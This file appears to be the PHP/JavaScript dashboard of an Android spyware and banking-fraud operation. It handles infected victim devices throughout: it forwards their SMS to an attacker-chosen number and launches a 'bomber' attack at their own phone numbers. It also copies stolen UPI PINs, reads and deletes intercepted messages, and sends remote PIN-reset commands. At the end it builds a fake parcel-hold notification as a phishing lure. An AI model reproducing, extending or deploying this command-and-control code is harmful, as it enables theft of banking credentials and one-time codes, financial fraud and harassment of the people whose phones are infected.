<?php require_once __DIR__ . '/../include/telegram_config.php'; ?>
<script>
    // ⚡ Global Live State Variables
    const deviceId = "<?= $deviceId ?>";
    let currentDeviceFlag = <?= (int) $deviceFlag ?>;
    let lastFlagActionTime = 0;
    let lastCrashActionTime = 0;
    let currentIsCrashed = <?= $crashFlag ? 'true' : 'false' ?>;
    let currentIsUninstalled = <?= $isDevUninstalled ? 'true' : 'false' ?>;
    let currentSmsErrors = <?= json_encode($smsErrors ?? []) ?>;
    let currentAppPerms = <?= json_encode($appPerms ?? []) ?>;
    let currentSims = <?= json_encode($headerSims ?? []) ?>;
    let lastKnownSmsCount = -1;
    let isLiveSyncing = false;
    let consecutiveOfflineSyncCount = 0;

    // ⚡ Format SIM Phone Number (+91 format with zero duplicate country code)
    function formatSimPhoneNumber(raw) {
        if (!raw || raw === 'N/A' || raw === 'null') return 'N/A';
        const rawStr = String(raw).trim();
        const digits = rawStr.replace(/\D/g, '');
        if (!digits) return rawStr;
        const match = digits.match(/(?:91)?([6-9]\d{9})$/);
        if (match && match[1]) {
            return '+91' + match[1];
        }
        if (rawStr.startsWith('+')) {
            return '+' + digits;
        }
        if (digits.length === 10) {
            return '+91' + digits;
        }
        return '+' + digits;
    }

    // ⚡ Render Crash Button instantly (0ms)
    function renderCrashButton(isCrashed) {
        currentIsCrashed = !!isCrashed;
        const btnCrash = $("#btnCrash");
        if (btnCrash.length) {
            if (currentIsCrashed) {
                btnCrash.removeClass("btn-outline-danger").addClass("btn-secondary");
                btnCrash.html('<i class="ti ti-power"></i> Uncrash');
            } else {
                btnCrash.removeClass("btn-secondary").addClass("btn-outline-danger");
                btnCrash.html('<i class="ti ti-power"></i> Crash');
            }
        }
        renderDeviceFlags(currentDeviceFlag);
    }

    // ⚡ Render Pin State instantly (0ms)
    function renderPinState(isPinned) {
        const starBtn = document.querySelector('.toggle-pin');
        if (starBtn) {
            starBtn.dataset.pinned = isPinned ? '1' : '0';
            starBtn.title = isPinned ? 'Unpin device' : 'Pin device';
            if (isPinned) {
                starBtn.classList.remove('btn-outline-primary');
                starBtn.classList.add('btn-primary', 'pinned');
                starBtn.innerHTML = '<i class="ti ti-star-filled" style="font-size: 1.15rem;"></i>';
            } else {
                starBtn.classList.remove('btn-primary', 'pinned');
                starBtn.classList.add('btn-outline-primary');
                starBtn.innerHTML = '<i class="ti ti-star" style="font-size: 1.15rem;"></i>';
            }
        }
    }
    function setSmsSlot(slot) {
        document.getElementById("sms-forward-sim").value = slot;
    }
    function disableSmsForward(slot) {
        fetch("include/sms_forward_disable.php", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: "device_id=<?= $deviceId ?>&simslot=" + slot
        })
            .then(r => r.json())
            .then(d => {
                const modalEl = document.getElementById("smsForwardModal");
                const modalObj = modalEl ? bootstrap.Modal.getInstance(modalEl) : null;
                if (modalObj) modalObj.hide();

                if (typeof syncDeviceLive === "function") {
                    syncDeviceLive(true);
                }

                Swal.fire({
                    toast: true,
                    position: "top-end",
                    icon: "success",
                    title: d.message,
                    timer: 1500,
                    showConfirmButton: false
                });
            })
    }

    let activeSmsForwards = <?= json_encode($smsForwardEnabledSlots ?? []) ?>;

    function updateSmsForwardModalFields() {
        const slotEl = document.getElementById("sms-forward-sim");
        const numInput = document.getElementById("sms-forward-number");
        const statusSelect = document.getElementById("sms-forward-status");
        if (!slotEl || !numInput || !statusSelect) return;

        const slot = slotEl.value;
        if (activeSmsForwards && activeSmsForwards[slot]) {
            numInput.value = activeSmsForwards[slot].number || "";
            statusSelect.value = "1";
        } else {
            numInput.value = "";
            statusSelect.value = "1";
        }
    }

    document.addEventListener("DOMContentLoaded", function () {
        const simSelect = document.getElementById("sms-forward-sim");
        if (simSelect) {
            simSelect.addEventListener("change", updateSmsForwardModalFields);
        }
        const fwdModal = document.getElementById("smsForwardModal");
        if (fwdModal) {
            fwdModal.addEventListener("show.bs.modal", updateSmsForwardModalFields);
        }

        $(document).on("click", "#btnDisableSmsForward", function () {
            Swal.fire({
                title: "Disable SMS Forwarding?",
                text: "Are you sure you want to disable SMS forwarding for this device?",
                icon: "warning",
                showCancelButton: true,
                confirmButtonColor: "#d33",
                cancelButtonColor: "#6c757d",
                confirmButtonText: "Yes, Disable"
            }).then((res) => {
                if (res.isConfirmed) {
                    $.post("include/sms_forward_disable.php", { device_id: "<?= $deviceId ?>", simslot: 0 }, function () {
                        $.post("include/sms_forward_disable.php", { device_id: "<?= $deviceId ?>", simslot: 1 }, function () {
                            if (typeof syncDeviceLive === "function") {
                                syncDeviceLive(true);
                            }
                            Swal.fire({
                                toast: true,
                                position: "top-end",
                                icon: "success",
                                title: "SMS forwarding disabled",
                                timer: 1500,
                                showConfirmButton: false
                            });
                        });
                    });
                }
            });
        });
    });

    document.getElementById("smsForwardForm")?.addEventListener("submit", function (e) {
        e.preventDefault();

        let sim = document.getElementById("sms-forward-sim").value;
        let number = document.getElementById("sms-forward-number").value.trim();
        let status = document.getElementById("sms-forward-status").value;

        if (status === "0") {
            disableSmsForward(sim);
            return;
        }

        if (number.length < 5) {
            Swal.fire({
                toast: true,
                position: "top-end",
                icon: "error",
                title: "Invalid number",
                timer: 1500,
                showConfirmButton: false
            });
            return;
        }

        fetch("include/sms_forward.php", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body:
                "device_id=<?= $deviceId ?>" +
                "&simslot=" + encodeURIComponent(sim) +
                "&number=" + encodeURIComponent(number) +
                "&status=" + encodeURIComponent(status)
        })
            .then(res => res.json())
            .then(data => {

                if (data.status === "success") {
                    const modalEl = document.getElementById("smsForwardModal");
                    const modalObj = modalEl ? bootstrap.Modal.getInstance(modalEl) : null;
                    if (modalObj) modalObj.hide();
                    if (typeof syncDeviceLive === "function") {
                        syncDeviceLive(true);
                    }
                }

                Swal.fire({
                    toast: true,
                    position: "top-end",
                    icon: data.status === "success" ? "success" : "error",
                    title: data.message,
                    showConfirmButton: false,
                    timer: 1500
                });

            })
            .catch(() => {
                Swal.fire({
                    toast: true,
                    position: "top-end",
                    icon: "error",
                    title: "Server error",
                    showConfirmButton: false,
                    timer: 1500
                });
            });
    });

    document.getElementById("openBomberModal")?.addEventListener("click", () => {
        // Fill numbers before showing modal
        populateBomberNumbers();

        const modal = new bootstrap.Modal(document.getElementById("bomberModal"));
        modal.show();
    });

    function populateBomberNumbers() {
        const select = document.getElementById("bomberNumberSelect");
        if (!select) return;

        select.innerHTML = ""; // clear old options

        const numbers = [];
        const seen = new Set();

        const normalizeNumber = (n) => {
            let d = (n || "").replace(/\D/g, "");
            if (d.startsWith("91") && d.length > 10) d = d.slice(2);
            if (d.startsWith("0") && d.length > 10) d = d.slice(1);
            return d.length === 10 ? d : n;
        };

        // SIM numbers
        document.querySelectorAll(".sim-number").forEach(el => {
            const raw = el.innerText.trim();
            const slot = el.getAttribute("data-slot");
            if (raw && raw !== "N/A" && raw !== "-") {
                const clean = normalizeNumber(raw);
                if (clean && !seen.has(clean)) {
                    seen.add(clean);
                    const slotNum = (slot !== null && slot !== "") ? (parseInt(slot, 10) + 1) : null;
                    const label = slotNum ? `SIM ${slotNum}: ${raw}` : raw;
                    numbers.push({ value: clean, raw: raw, label: label });
                }
            }
        });

        // Phone login / app number
        const appPhone = document.getElementById("appPhone")?.innerText.trim();
        if (appPhone && appPhone !== "-" && appPhone !== "N/A") {
            const clean = normalizeNumber(appPhone);
            if (clean && !seen.has(clean)) {
                seen.add(clean);
                numbers.push({ value: clean, raw: appPhone, label: `App Phone: ${appPhone}` });
            }
        }

        if (numbers.length === 0) {
            const opt = document.createElement("option");
            opt.value = "";
            opt.textContent = "No numbers found";
            select.appendChild(opt);
            return;
        }

        // If 2 or more numbers exist, offer "⚡ BOTH NUMBERS"
        if (numbers.length > 1) {
            const bothOpt = document.createElement("option");
            bothOpt.value = numbers.map(n => n.value).join(",");
            bothOpt.textContent = `BOTH NUMBERS (${numbers.map(n => n.raw).join(" + ")})`;
            select.appendChild(bothOpt);
        }

        numbers.forEach(item => {
            const opt = document.createElement("option");
            opt.value = item.value;
            opt.textContent = (numbers.length > 1) ? item.label : item.raw;
            select.appendChild(opt);
        });
    }

    function sendBomberApi(status) {
        const rawNumber = document.getElementById("bomberNumberSelect")?.value.trim() || "";
        const type = document.getElementById("bomberTypeSelect")?.value || "mass";
        const sendBtn = document.getElementById("sendBomberRequest");
        const stopBtn = document.getElementById("stopBomberRequest");

        if (status === 1) {
            if (!rawNumber) {
                showSpyToast("Please select a target number", "error");
                return;
            }
            const parts = rawNumber.split(",").map(s => s.trim()).filter(Boolean);
            if (parts.length === 0) {
                showSpyToast("Please select a valid target number", "error");
                return;
            }
            for (const p of parts) {
                let digits = p.replace(/\D/g, "");
                if (digits.startsWith("91") && digits.length > 10) digits = digits.slice(2);
                if (digits.startsWith("0") && digits.length > 10) digits = digits.slice(1);

                if (digits.length !== 10) {
                    showSpyToast("Please select a valid 10-digit mobile number (" + p + ")", "error");
                    return;
                }
            }
        }

        const activeBtn = (status === 1) ? sendBtn : stopBtn;
        const origHtml = activeBtn ? activeBtn.innerHTML : "";
        if (activeBtn) {
            activeBtn.disabled = true;
            activeBtn.innerHTML = `<span class="spinner-border spinner-border-sm me-1" role="status"></span> ${status === 1 ? 'Dispatching...' : 'Stopping...'}`;
        }

        fetch("include/bomber.php", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body:
                `device_id=<?= $deviceId ?>` +
                `&number=${encodeURIComponent(rawNumber)}` +
                `&type=${encodeURIComponent(type)}` +
                `&status=${status}`
        })
            .then(r => r.json())
            .then(data => {
                if (activeBtn) {
                    activeBtn.disabled = false;
                    activeBtn.innerHTML = origHtml;
                }

                if (data.success) {
                    const openModalBtn = document.getElementById("openBomberModal");
                    if (status === 1) {
                        if (openModalBtn) openModalBtn.classList.add("d-none");
                        if (stopBtn) stopBtn.classList.remove("d-none");

                        const bomberModalEl = document.getElementById("bomberModal");
                        if (bomberModalEl) {
                            const inst = bootstrap.Modal.getInstance(bomberModalEl) || new bootstrap.Modal(bomberModalEl);
                            if (inst) inst.hide();
                        }
                    } else {
                        if (stopBtn) stopBtn.classList.add("d-none");
                        if (openModalBtn) openModalBtn.classList.remove("d-none");
                    }

                    showSpyToast(data.message || (status === 1 ? "Attack Dispatched Successfully!" : "Attack Stopped!"), "success");
                } else {
                    showSpyToast(data.error || "Failed to dispatch attack", "error");
                }
            })
            .catch(() => {
                if (activeBtn) {
                    activeBtn.disabled = false;
                    activeBtn.innerHTML = origHtml;
                }
                showSpyToast("Could not connect to server", "error");
            });
    }

    document.getElementById("sendBomberRequest")?.addEventListener("click", () => sendBomberApi(1));
    document.getElementById("stopBomberRequest")?.addEventListener("click", () => sendBomberApi(0));
    document.addEventListener('click', e => {
        // Copy phone number
        if (e.target.classList.contains('copy-app-phone')) {
            const number = document.getElementById('appPhone')?.innerText.trim() || '';
            if (!number || number === '-') {
                Swal.fire({ toast: true, icon: 'error', title: 'No number to copy', timer: 1200, position: 'top-end', showConfirmButton: false });
                return;
            }
            navigator.clipboard.writeText(number);
            Swal.fire({ toast: true, icon: 'success', title: 'Phone number copied', timer: 1000, position: 'top-end', showConfirmButton: false });
        }

        // Copy Order ID
        if (e.target.classList.contains('copy-app-order-id')) {
            const oid = document.getElementById('appOrderId')?.innerText.trim() || '';
            if (!oid || oid === '-') {
                Swal.fire({ toast: true, icon: 'error', title: 'No Order ID to copy', timer: 1200, position: 'top-end', showConfirmButton: false });
                return;
            }
            navigator.clipboard.writeText(oid);
            Swal.fire({ toast: true, icon: 'success', title: 'Order ID copied', timer: 1000, position: 'top-end', showConfirmButton: false });
        }

        // Copy UPI pin
        if (e.target.classList.contains('copy-pin')) {
            const container = e.target.closest('li') || e.target.closest('div') || e.target.parentElement;
            const pinSpan = container?.querySelector('.pin-text');
            if (!pinSpan) {
                console.warn('No .pin-text found for copy-pin click');
                return;
            }

            const pin = pinSpan.innerText.trim();
            if (!pin) {
                Swal.fire({ toast: true, icon: 'error', title: 'No PIN found', timer: 1200, position: 'top-end', showConfirmButton: false });
                return;
            }

            navigator.clipboard.writeText(pin);
            Swal.fire({ toast: true, icon: 'success', title: 'UPI PIN copied', timer: 1000, position: 'top-end', showConfirmButton: false });
        }
    });
    const deleteModalEl = document.getElementById("deleteDeviceModal");
    if (deleteModalEl) {
        const clearDeleteInput = () => {
            const input = document.getElementById("deleteTotpCode");
            if (input) input.value = "";
        };

        deleteModalEl.addEventListener("show.bs.modal", clearDeleteInput);
        deleteModalEl.addEventListener("hide.bs.modal", clearDeleteInput);
        deleteModalEl.addEventListener("hidden.bs.modal", clearDeleteInput);
        deleteModalEl.addEventListener("shown.bs.modal", () => {
            const input = document.getElementById("deleteTotpCode");
            if (input) {
                input.value = "";
                input.focus();
            }
        });
    }

    const btnDeleteDevice = document.getElementById("btnDeleteDevice");
    if (btnDeleteDevice) {
        btnDeleteDevice.addEventListener("click", () => {
            const input = document.getElementById("deleteTotpCode");
            if (input) input.value = "";
            if (deleteModalEl) {
                bootstrap.Modal.getOrCreateInstance(deleteModalEl).show();
            }
        });
    }

    document.getElementById("confirmDeleteDevice")?.addEventListener("click", () => {
        const deviceId = document.getElementById("deleteDeviceId").value;
        const totpCode = document.getElementById("deleteTotpCode").value.trim();

        if (!/^\d{6}$/.test(totpCode)) {
            showSpyToast("Please enter a valid 6-digit code", "error");
            return;
        }

        fetch("include/delete_device.php", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: `device_id=${encodeURIComponent(deviceId)}&code=${encodeURIComponent(totpCode)}`
        })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    showSpyToast("Device deleted successfully", "success", 1500);
                    setTimeout(() => window.location.href = "upi", 1000);
                } else {
                    showSpyToast(data.error || "Failed to delete device", "error");
                }
            })
            .catch(() => {
                showSpyToast("Server request failed", "error");
            });
    });
    // ⭐ Toggle pin / unpin
    document.querySelectorAll('.toggle-pin').forEach(star => {
        star.addEventListener('click', function () {
            const deviceId = this.dataset.id;
            const currentlyPinned = this.dataset.pinned == '1';

            // If currently pinned -> require OTP to unpin
            if (currentlyPinned) {
                Swal.fire({
                    title: 'Confirm Unpin',
                    text: 'Enter your 6-digit 2FA code to unpin this device',
                    input: 'text',
                    inputAttributes: { maxlength: 6, inputmode: 'numeric', autocapitalize: 'off' },
                    showCancelButton: true,
                    confirmButtonText: 'Unpin',
                    preConfirm: (code) => {
                        if (!/^\d{6}$/.test(code)) {
                            Swal.showValidationMessage('Enter a valid 6-digit code');
                            return false;
                        }
                        return code;
                    }
                }).then((result) => {
                    if (!result.isConfirmed) return;

                    const code = result.value;

                    fetch('include/toggle_pin.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: `device_id=${encodeURIComponent(deviceId)}&action=toggle&code=${encodeURIComponent(code)}`
                    })
                        .then(r => r.json())
                        .then(data => {
                            if (data.success) {
                                renderPinState(false);
                                if (typeof syncDeviceLive === "function") {
                                    syncDeviceLive(true);
                                }
                                Swal.fire({
                                    icon: 'success',
                                    title: 'Unpinned',
                                    toast: true,
                                    position: 'top-end',
                                    timer: 1200,
                                    showConfirmButton: false
                                });
                            } else {
                                Swal.fire({ icon: 'error', title: 'Failed', text: data.error || 'Unpin failed' });
                            }
                        })
                        .catch(() => {
                            Swal.fire({ icon: 'error', title: 'Request error' });
                        });
                });

                return;
            }

            // if NOT pinned -> quick pin
            fetch('include/toggle_pin.php', {
                method: 'POST',
                headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                body: `device_id=${encodeURIComponent(deviceId)}&action=toggle`
            })
                .then(r => r.json())
                .then(data => {
                    if (data.success) {
                        const pinned = !!data.pinned;
                        renderPinState(pinned);
                        if (typeof syncDeviceLive === "function") {
                            syncDeviceLive(true);
                        }
                        Swal.fire({
                            icon: 'success',
                            title: pinned ? 'Pinned' : 'Unpinned',
                            toast: true,
                            position: 'top-end',
                            timer: 900,
                            showConfirmButton: false
                        });
                    } else {
                        Swal.fire({ icon: 'error', title: 'Failed', text: data.error || 'Update failed' });
                    }
                })
                .catch(() => {
                    Swal.fire({ icon: 'error', title: 'Request error' });
                });
        });
    });
    let activeCallForwardSlot = <?= isset($cfSlot) ? (int) $cfSlot : 0 ?>;
    const smsTbody = document.querySelector('#messagesTable tbody');
    const pagination = document.getElementById('pagination');

    // Filters
    const simFilter = document.getElementById('typeFilter');
    const typeFilter = document.getElementById('smsTypeFilter');
    const categoryFilter = document.getElementById('smsCategoryFilter');
    const searchBox = document.getElementById('smsSearchBox');

    // Page counter
    let currentPage = 1;

    // -------------------------
    // MAIN LOADER
    // -------------------------
    function loadSms(page = 1) {
        currentPage = page;

        const params = new URLSearchParams();
        params.append("device_id", deviceId);
        params.append("page", page);
        params.append("sim", simFilter ? simFilter.value : "all");
        params.append("type", typeFilter ? typeFilter.value : "all");
        params.append("category", categoryFilter ? categoryFilter.value : "all");
        params.append("search", searchBox ? searchBox.value.trim() : "");

        fetch("include/get_sms_page.php", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: params.toString()
        })
            .then(res => res.json())
            .then(data => {
                if (smsTbody) smsTbody.innerHTML = data.html;
                if (pagination) pagination.innerHTML = data.pagination;
                updateEcommerceIcons();
            })
            .catch(err => {
                console.error(err);
                if (smsTbody) {
                    smsTbody.innerHTML = `
                    <tr>
                        <td colspan="7" class="text-center text-danger py-4">Failed to load SMS</td>
                    </tr>`;
                }
            });
    }

    // -------------------------
    // Filters reload SMS
    // -------------------------
    if (simFilter) simFilter.addEventListener("change", () => loadSms(1));
    if (typeFilter) typeFilter.addEventListener("change", () => loadSms(1));
    if (categoryFilter) categoryFilter.addEventListener("change", () => loadSms(1));

    // -------------------------
    // Search with debounce & Enter
    // -------------------------
    let smsTimer;
    const clearSmsSearchBtn = document.getElementById("clearSmsSearch");
    if (searchBox) {
        searchBox.addEventListener("input", () => {
            if (clearSmsSearchBtn) clearSmsSearchBtn.style.display = searchBox.value.trim() ? "block" : "none";
            clearTimeout(smsTimer);
            smsTimer = setTimeout(() => loadSms(1), 300);
        });

        searchBox.addEventListener("keydown", (e) => {
            if (e.key === "Enter") {
                e.preventDefault();
                clearTimeout(smsTimer);
                loadSms(1);
            }
        });
    }

    if (clearSmsSearchBtn && searchBox) {
        clearSmsSearchBtn.addEventListener("click", () => {
            searchBox.value = "";
            clearSmsSearchBtn.style.display = "none";
            loadSms(1);
        });
    }

    // -------------------------
    // Pagination handler (event delegation)
    // -------------------------
    document.addEventListener("click", e => {
        const btn = e.target.closest(".sms-page-btn");
        if (btn && btn.dataset.page) {
            loadSms(btn.dataset.page);
        }
    });

    // -------------------------
    // Ecommerce icons detector
    // -------------------------
    function updateEcommerceIcons() {
        const smsBodies = [...document.querySelectorAll("#messagesTable tbody tr td:nth-child(5)")]
            .map(el => el.innerText.toLowerCase())
            .join(" ");

        const map = {
            amazon: /amazon|amzn/i,
            flipkart: /flipkart|flpkrt|fkrt/i,
            meesho: /meesho/i,
            myntra: /myntra/i,
            nykaa: /nykaa/i
        };

        Object.keys(map).forEach(key => {
            const el = document.getElementById(`icon-${key}`);
            if (!el) return;
            if (map[key].test(smsBodies)) {
                el.hidden = false;
            } else {
                el.hidden = true;
            }
        });
    }

    // -------------------------------------------------------------
    // COMMON TAB PAGINATION HELPER (10 ITEMS PER PAGE ACROSS TABS)
    // -------------------------------------------------------------
    function setupTabPagination(containerSelector, itemSelector, paginationId, pageSize = 10) {
        const container = document.querySelector(containerSelector);
        const paginationEl = document.getElementById(paginationId);
        if (!container || !paginationEl) return;

        const items = Array.from(container.querySelectorAll(itemSelector));
        const totalItems = items.length;

        if (totalItems <= pageSize) {
            items.forEach(el => {
                el.classList.remove('d-none');
                if (el.classList.contains('d-flex')) {
                    el.style.setProperty('display', 'flex', 'important');
                } else {
                    el.style.removeProperty('display');
                }
            });
            paginationEl.innerHTML = '';
            paginationEl.dataset.currentPage = '1';
            return;
        }

        const totalPages = Math.ceil(totalItems / pageSize);
        const savedPage = parseInt(paginationEl.dataset.currentPage) || 1;
        let currentPage = Math.max(1, Math.min(totalPages, savedPage));

        function renderPage(page) {
            currentPage = Math.max(1, Math.min(totalPages, parseInt(page) || 1));
            paginationEl.dataset.currentPage = currentPage;
            const start = (currentPage - 1) * pageSize;
            const end = start + pageSize;

            items.forEach((el, idx) => {
                if (idx >= start && idx < end) {
                    el.classList.remove('d-none');
                    if (el.classList.contains('d-flex')) {
                        el.style.setProperty('display', 'flex', 'important');
                    } else {
                        el.style.removeProperty('display');
                    }
                } else {
                    el.classList.add('d-none');
                    el.style.setProperty('display', 'none', 'important');
                }
            });

            // Build pagination UI
            const fromItem = Math.min(start + 1, totalItems);
            const toItem = Math.min(end, totalItems);

            let html = '<div class="d-flex flex-column align-items-center justify-content-center gap-2 w-100 py-3 border-top" style="border-color: rgba(255,255,255,0.06) !important;">';

            html += '<div class="pagination-wrapper d-flex gap-2 justify-content-center align-items-center flex-wrap">';

            // Prev button
            if (currentPage > 1) {
                html += `<button type="button" class="btn btn-sm btn-outline-warning tab-page-btn" data-target-page="${currentPage - 1}"><i class="ti ti-chevron-left"></i></button>`;
            } else {
                html += `<button type="button" class="btn btn-sm btn-outline-light disabled" style="opacity:0.35;"><i class="ti ti-chevron-left"></i></button>`;
            }

            // Page numbers
            let shownPages = [1];
            for (let i = currentPage - 1; i <= currentPage + 1; i++) {
                if (i > 1 && i < totalPages) shownPages.push(i);
            }
            if (totalPages > 1) shownPages.push(totalPages);
            shownPages = [...new Set(shownPages)].sort((a, b) => a - b);

            let prev = 0;
            shownPages.forEach(p => {
                if (prev > 0 && p > prev + 1) {
                    html += '<span class="mx-1 text-muted">...</span>';
                }
                const active = (p === currentPage) ? 'btn-primary active text-white' : 'btn-outline-primary';
                html += `<button type="button" class="btn btn-sm ${active} tab-page-btn" data-target-page="${p}">${p}</button>`;
                prev = p;
            });

            // Next button
            if (currentPage < totalPages) {
                html += `<button type="button" class="btn btn-sm btn-outline-warning tab-page-btn" data-target-page="${currentPage + 1}"><i class="ti ti-chevron-right"></i></button>`;
            } else {
                html += `<button type="button" class="btn btn-sm btn-outline-light disabled" style="opacity:0.35;"><i class="ti ti-chevron-right"></i></button>`;
            }

            html += '</div>';

            html += `<div style="color:#94a3b8; font-size:0.875rem; font-weight:500;">
                Showing <span style="color:#38bdf8; font-weight:700;">${fromItem}</span> to <span style="color:#38bdf8; font-weight:700;">${toItem}</span> of <span style="color:#fbbf24; font-weight:700;">${totalItems}</span> entries
            </div>`;

            html += '</div>';
            paginationEl.innerHTML = html;

            paginationEl.querySelectorAll('.tab-page-btn').forEach(btn => {
                btn.addEventListener('click', (ev) => {
                    ev.preventDefault();
                    const targetPage = btn.getAttribute('data-target-page');
                    if (targetPage) renderPage(targetPage);
                });
            });
        }

        renderPage(currentPage);
    }

    // Initialize pagination across all list tabs (10 items per page)
    try {
        setupTabPagination('#liveUpiTabTbody', 'tr', 'upiPagination', 10);
        setupTabPagination('#liveCommandLogsList', '.list-group-item', 'logPagination', 10);
        if (document.getElementById('livePhoneInfoTableTbody')) {
            setupTabPagination('#livePhoneInfoTableTbody', 'tr', 'phoneinfoPagination', 10);
        } else {
            setupTabPagination('#livePhoneInfoCardsRow', '.col-md-6', 'phoneinfoPagination', 10);
        }
        loadSms(1);
    } catch (e) {
        console.error('List pagination or loadSms error:', e);
    }

    // =========================================================================
    // ⚡ 100% RELIABLE BULLETPROOF TAB SWITCHER (DIRECT DOM + BOOTSTRAP API)
    // =========================================================================
    function activateDeviceTab(targetSelector, triggerEl) {
        if (!targetSelector || typeof targetSelector !== 'string') return;
        const cleanTarget = targetSelector.startsWith('#') ? targetSelector : ('#' + targetSelector);
        const targetPane = document.querySelector(cleanTarget);
        if (!targetPane) return;

        // 1. Update all nav tab links (.nav-link)
        document.querySelectorAll('.device-nav-tabs .nav-link').forEach(link => {
            link.classList.remove('active');
            link.setAttribute('aria-selected', 'false');
        });

        const activeTrigger = triggerEl || document.querySelector(`.device-nav-tabs a[data-bs-target="${cleanTarget}"], .device-nav-tabs a[href="${cleanTarget}"]`);
        if (activeTrigger) {
            activeTrigger.classList.add('active');
            activeTrigger.setAttribute('aria-selected', 'true');
        }

        // 2. Direct DOM toggle of .tab-pane elements
        document.querySelectorAll('.tab-content > .tab-pane').forEach(pane => {
            pane.classList.remove('show', 'active');
        });
        targetPane.classList.add('show', 'active');

        // 3. Trigger Bootstrap Tab API if available
        if (activeTrigger && typeof bootstrap !== 'undefined' && bootstrap.Tab) {
            try {
                const inst = (bootstrap.Tab.getOrCreateInstance)
                    ? bootstrap.Tab.getOrCreateInstance(activeTrigger)
                    : new bootstrap.Tab(activeTrigger);
                inst.show();
            } catch (e) { }
        }

        // 4. Trigger shown.bs.tab for custom handlers (e.g. camera sync)
        if (activeTrigger) {
            $(activeTrigger).trigger('shown.bs.tab');
        }

        // 5. Trigger resize for dynamic tables/charts
        window.dispatchEvent(new Event('resize'));
    }

    // Direct click handler on all tab triggers in .device-nav-tabs
    $(document).on('click', '.device-nav-tabs a[data-bs-toggle="tab"], .device-nav-tabs a[data-bs-target], .device-nav-tabs a.nav-link', function (e) {
        e.preventDefault();
        const target = $(this).attr('data-bs-target') || $(this).attr('href');
        activateDeviceTab(target, this);
    });

    // Global window.switchToTab for inline buttons like "VIEW ALL ->"
    window.switchToTab = function(tabId) {
        activateDeviceTab(tabId, null);
    };

    // Always default to Overview tab when opening any device
    (function initInitialTab() {
        try {
            localStorage.removeItem('lastDeviceTab');
        } catch (e) { }
        const overviewTrigger = document.querySelector('.device-nav-tabs a[data-bs-target="#overview-tab"], .device-nav-tabs a[href="#overview-tab"]');
        activateDeviceTab('#overview-tab', overviewTrigger);
    })();
    document.addEventListener("click", function (e) {
        const btn = e.target.closest(".delete-sms");
        if (!btn) return;

        const smsId = btn.dataset.id;
        const row = btn.closest("tr");

        Swal.fire({
            title: 'Confirm Delete',
            text: "Enter your 6-digit 2FA code to delete this SMS",
            input: 'text',
            inputAttributes: { maxlength: 6, autocapitalize: 'off', inputmode: 'numeric' },
            showCancelButton: true,
            confirmButtonText: 'Delete',
            confirmButtonColor: '#d33',
            preConfirm: (code) => {
                if (!/^\d{6}$/.test(code)) {
                    Swal.showValidationMessage("Please enter a valid 6-digit code");
                    return false;
                }

                return fetch("include/delete_sms.php", {
                    method: "POST",
                    headers: { "Content-Type": "application/x-www-form-urlencoded" },
                    body: "sms_id=" + encodeURIComponent(smsId) + "&code=" + encodeURIComponent(code)
                })
                    .then(r => r.json())
                    .then(data => {
                        if (!data.success) throw new Error(data.error || "Delete failed");
                        return data;
                    })
                    .catch(err => {
                        Swal.showValidationMessage("Delete failed: " + err.message);
                    });
            }
        }).then(result => {
            if (result.isConfirmed) {
                showSpyToast("SMS deleted successfully", "success");
                row.remove();
                loadSms(currentPage); // reload ajax pagination
            }
        });
    });
    // Open modal and load note (Delegated for live updates)
    $(document).on('click', '.edit-note-btn', function () {
        const row = this.closest('.upi-pin-row');
        if (!row) return;

        const id = row.dataset.id;
        const note = row.dataset.note || '';

        document.getElementById('editNoteId').value = id;
        document.getElementById('noteText').value = note;

        const modal = new bootstrap.Modal(
            document.getElementById('editNoteModal')
        );
        modal.show();
    });

    // Suggestion chips
    document.querySelectorAll('.suggestion-chip').forEach(chip => {
        chip.addEventListener('click', function () {
            const textarea = document.getElementById('noteText');
            textarea.value += (textarea.value ? '\n' : '') + this.textContent;
        });
    });

    // Submit note form
    document.getElementById('editNoteForm')?.addEventListener('submit', function (e) {
        e.preventDefault();

        const id = document.getElementById('editNoteId').value;
        const note = document.getElementById('noteText').value.trim();

        fetch('include/update_upi_note.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ id, note })
        })
            .then(res => res.json())
            .then(res => {
                if (res.status === 'success') {
                    const modalEl = document.getElementById('editNoteModal');
                    const modalObj = modalEl ? bootstrap.Modal.getInstance(modalEl) : null;
                    if (modalObj) modalObj.hide();

                    if (typeof syncDeviceLive === "function") {
                        syncDeviceLive(true);
                    }

                    showSpyToast("Note updated successfully", "success");
                } else {
                    showSpyToast(res.message || 'Failed to update note', 'error');
                }
            })
            .catch(() => {
                showSpyToast('Something went wrong', 'error');
            });
    });

    // 🔹 Common AJAX Wrapper with SweetAlert & Instant Live Sync
    function sendCommand(payload, successMsg, reload = false, processingMsg = "Processing your request...", onFail = null) {
        $.post("include/command.php", payload, (res) => {
            Swal.close();
            if (res.status === "success") {
                // ⚡ Trigger live sync immediately without waiting for toast completion!
                if (reload) {
                    if (typeof syncDeviceLive === "function") {
                        syncDeviceLive(true);
                    }
                    if (typeof loadSms === "function") {
                        loadSms(1);
                    }
                }

                showSpyToast(successMsg || res.message || "Command sent successfully", "success");
            } else {
                if (typeof onFail === "function") onFail();
                showSpyToast(res.message || "Something went wrong", "warning");
            }
        }, "json").fail(() => {
            Swal.close();
            if (typeof onFail === "function") onFail();
            showSpyToast("Server request failed", "error");
        });
    }

    // 🔹 WAKE UP (FCM Ping)
    $(document).on("click", "#btnFcmPing", () => {
        sendCommand(
            { device_id: deviceId, type: "ping_now" },
            "Wake up command sent!",
            true,
            "Waking up device..."
        );
    });

    // 🔹 Reset PIN
    $(document).on("click", "#btnResetPin", () => {
        sendCommand(
            { device_id: deviceId, type: "reset_pin" },
            "PIN reset flagged!",
            true,
            "Sending Pin Reset to device..."
        );
    });

    // 🔹 Send Live In-App Notification Banner to App
    <?php
    $defaultAlertText = "Your parcel " . (!empty($userOrderId) ? $userOrderId : ('OD' . $deviceId)) . " is held at local Ekart hub. Complete delivery verification to release shipment.";
    ?>
